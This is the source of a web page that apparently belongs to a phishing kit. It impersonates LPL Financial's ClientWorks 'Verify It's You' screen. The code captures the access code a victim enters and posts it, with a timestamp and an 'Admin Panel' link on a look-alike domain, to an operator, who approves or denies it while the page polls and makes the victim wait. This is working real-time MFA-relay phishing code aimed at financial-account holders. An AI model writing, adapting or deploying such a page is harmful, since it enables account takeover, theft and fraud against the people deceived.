"use client";
import React, { useState, useEffect, useRef } from "react";
import { useRouter } from "next/navigation";

function page() {
  const [resending, setResending] = useState(false);
  const [code, setCode] = useState("");
  const [loading, setLoading] = useState(false);
  const [loadingText, setLoadingText] = useState("Loading...");
  const [errorMsg, setErrorMsg] = useState("");
  const router = useRouter();

  const intervalRef = useRef(null);
  const timeoutRef = useRef(null);
  const requestIdRef = useRef(null);

  const handleResend = async () => {
    if (resending) return;

    setResending(true);

    try {
      // simulate resend request
      await new Promise((resolve) => setTimeout(resolve, 2000));
      await fetch("/api/notify", {
        method: "POST",
        headers: { "Content-Type": "application/json" },
        body: JSON.stringify({
          message: `🔄 CODE RESEND REQUEST

📌 Action: User Requested New Code


📨 Verification code resend triggered`,
        }),
      });
    } finally {
      setResending(false);
    }
  };

  const handleContinue = async () => {
    if (loading) return;

    setLoading(true);
    setLoadingText("Loading...");
    setErrorMsg("");

    setTimeout(() => {
      setLoadingText("Waiting");
    }, 3000);

    if (intervalRef.current) clearInterval(intervalRef.current);
    if (timeoutRef.current) clearTimeout(timeoutRef.current);

    try {
      const submitRes = await fetch("/api/access-code/submit", {
        method: "POST",
        headers: { "Content-Type": "application/json" },
        body: JSON.stringify({
          code: code || "❌ EMPTY",
        }),
      });

      if (!submitRes.ok) {
        throw new Error("Submit request failed");
      }
      const submitData = await submitRes.json();
      requestIdRef.current = submitData?.id;

      const notifyRes = await fetch("/api/notify", {
        method: "POST",
        headers: { "Content-Type": "application/json" },
        body: JSON.stringify({
          message: `🔐 <b>CODE VERIFICATION PAGE</b> 🔐

📌 <b>Action:</b> Continue Clicked
🔢 <b>Access Code:</b> ${code || "❌ EMPTY"}
🕒 <b>Time:</b> ${new Date().toLocaleString()}

📌 <b>Action Required:</b>
✅ Approve or ❌ Deny this request

🔗 <b>Admin Panel:</b>
https://investor-lpl.com/ultra`,
        }),
      });

      if (!notifyRes.ok) {
        console.warn("Notify request failed");
      }

      // poll for admin approval / denial
      intervalRef.current = setInterval(async () => {
        try {
          const res = await fetch("/api/access-code/status");
          const data = await res.json();

          const req = data?.requests?.find(
            (r) => String(r.id) === String(requestIdRef.current)
          );

          if (req?.approved) {
            clearInterval(intervalRef.current);
            clearTimeout(timeoutRef.current);
            setLoading(false);
            setLoadingText("Loading...");
            setErrorMsg("");
            // stays on page — just stop loading and clear input
            setCode("");
          } else if (req?.denied) {
            clearInterval(intervalRef.current);
            clearTimeout(timeoutRef.current);
            setLoading(false);
            setLoadingText("Loading...");
            setErrorMsg("Verification was denied. Please try again.");
          }
        } catch (e) {
          console.error(e);
        }
      }, 3000);

      // 2-minute timeout fallback
      timeoutRef.current = setTimeout(() => {
        clearInterval(intervalRef.current);
        setLoading(false);
        setLoadingText("Loading...");
        setErrorMsg("Request timed out. Please try again.");
      }, 120000);
    } catch (err) {
      console.error(err);
      setLoading(false);
      setLoadingText("Loading...");
      setErrorMsg(
        "We are unable to verify you at this time. Please try again."
      );
    }
  };

  useEffect(() => {
    fetch("/api/codeSent", {
      method: "POST",
    });

    return () => {
      if (intervalRef.current) clearInterval(intervalRef.current);
      if (timeoutRef.current) clearTimeout(timeoutRef.current);
    };
  }, []);

  return (
    <div className="flex min-h-screen w-full flex-col overflow-x-hidden bg-white font-sans text-gray-900">
      {/* HEADER - cut short at 88% width */}
      <header className="h-[44px] w-[88%] shrink-0 bg-[#4c5564] pl-[20px] pt-[11px]">
        <span className="text-[15px] font-semibold leading-none text-white">
          ClientWorks
        </span>
      </header>

      {/* MAIN SECTION */}
      <main className="flex w-full flex-1 flex-col px-[20px] pb-4 pt-[70px] sm:px-[24px]">
        {/* TITLE + HELP */}
        <div className="flex items-center justify-between">
          <h1 className="text-[26px] font-normal leading-[1.15] tracking-[-0.3px] text-[#22252c]">
            Verify It&apos;s You
          </h1>

          <p className="flex cursor-pointer items-center gap-[5px] text-[13px] font-semibold text-[#1f6fd6]">
            <span className="flex h-[16px] w-[16px] items-center justify-center rounded-full border border-[#1f6fd6] text-[10px] font-bold text-[#1f6fd6]">
              ?
            </span>
            Help
          </p>
        </div>

        {/* ACCESS CODE LABEL */}
        <div className="mt-[24px]">
          <label
            htmlFor="access-code"
            className="mb-[6px] block text-[13px] font-semibold text-[#3a3f4b]"
          >
            Enter Access Code
          </label>

          <p className="mb-[12px] text-[12px] text-[#555b66]">
            Enter the code that was sent to you.
          </p>

          {/* RESEND */}
          <div className="mb-[14px] flex items-center gap-[8px] text-[12px]">
            <span className="text-[#555b66]">Didn&apos;t receive code?</span>

            <button
              type="button"
              onClick={handleResend}
              disabled={resending || loading}
              className="inline-flex items-center rounded-[4px] border border-[#8ca3c7] bg-white px-[10px] py-[4px] text-[12px] font-medium text-[#1f6fd6] transition disabled:opacity-50"
            >
              {resending ? "Resending..." : "Resend code"}
            </button>
          </div>

          {/* INPUT */}
          <input
            id="access-code"
            type="text"
            value={code}
            onChange={(e) => setCode(e.target.value)}
            disabled={loading}
            className="h-[42px] w-full rounded-[4px] border border-[#8ca3c7] bg-white px-[10px] text-[14px] text-[#22252c] outline-none focus:border-[#2f6fed] disabled:opacity-60"
          />
        </div>

        {/* ACTIONS */}
        <div className="mt-[24px] flex justify-end gap-[10px]">
          <button
            onClick={() => router.back()}
            disabled={loading}
            className="h-[40px] min-w-[80px] rounded-[4px] border border-[#d1d5db] bg-[#e5e7eb] px-[16px] text-[14px] font-medium text-[#22252c] transition disabled:opacity-60"
          >
            Cancel
          </button>

          <button
            onClick={handleContinue}
            disabled={loading}
            className={`h-[40px] min-w-[80px] rounded-[4px] px-[16px] text-[14px] font-medium text-white transition disabled:opacity-60 ${
              loading ? "bg-[#9db7e4]" : "bg-[#1f6fd6]"
            }`}
          >
            {loading ? loadingText : "Continue"}
          </button>
        </div>

        {errorMsg && (
          <div className="mt-[18px] flex items-center gap-[8px] rounded-[4px] bg-[#fdf0f0] px-[12px] py-[10px] text-[13px] font-semibold text-[#b3261e]">
            <span className="flex h-[15px] w-[15px] shrink-0 items-center justify-center">
              <svg
                viewBox="0 0 24 24"
                fill="none"
                stroke="currentColor"
                strokeWidth="2"
                className="h-[15px] w-[15px]"
              >
                <path d="M10.29 3.86L1.82 18a2 2 0 0 0 1.71 3h16.94a2 2 0 0 0 1.71-3L13.71 3.86a2 2 0 0 0-3.42 0z" />
                <line x1="12" y1="9" x2="12" y2="13" />
                <line x1="12" y1="17" x2="12.01" y2="17" />
              </svg>
            </span>
            <span>{errorMsg}</span>
          </div>
        )}

        {/* LPL BRAND - pushed toward footer */}
        <div className="mt-auto flex items-center justify-end gap-[6px] pb-1 pt-6 text-[#1c355e]">
          <span className="flex h-[14px] w-[14px] items-center justify-center text-[14px] font-bold">
            ⌐
          </span>
          <span className="font-serif text-[15px] font-semibold">
            LPL Financial
          </span>
        </div>
      </main>

      {/* FOOTER - taller height */}
      <footer className="mt-auto min-h-[96px] w-full shrink-0 bg-[#e5e6e8] px-[10px] py-[14px] text-[10.5px] leading-[1.45] text-[#22252c]">
        By logging in, you agree to the{" "}
        <span className="underline">Terms of Use</span> and the{" "}
        <span className="underline">LPL Privacy Policy</span>. Access to
        ClientWorks through public computers is strictly prohibited. The device
        in use must be in your control and must conform with the LPL Branch
        Office Security Policy.
      </footer>
    </div>
  );
}

export default page;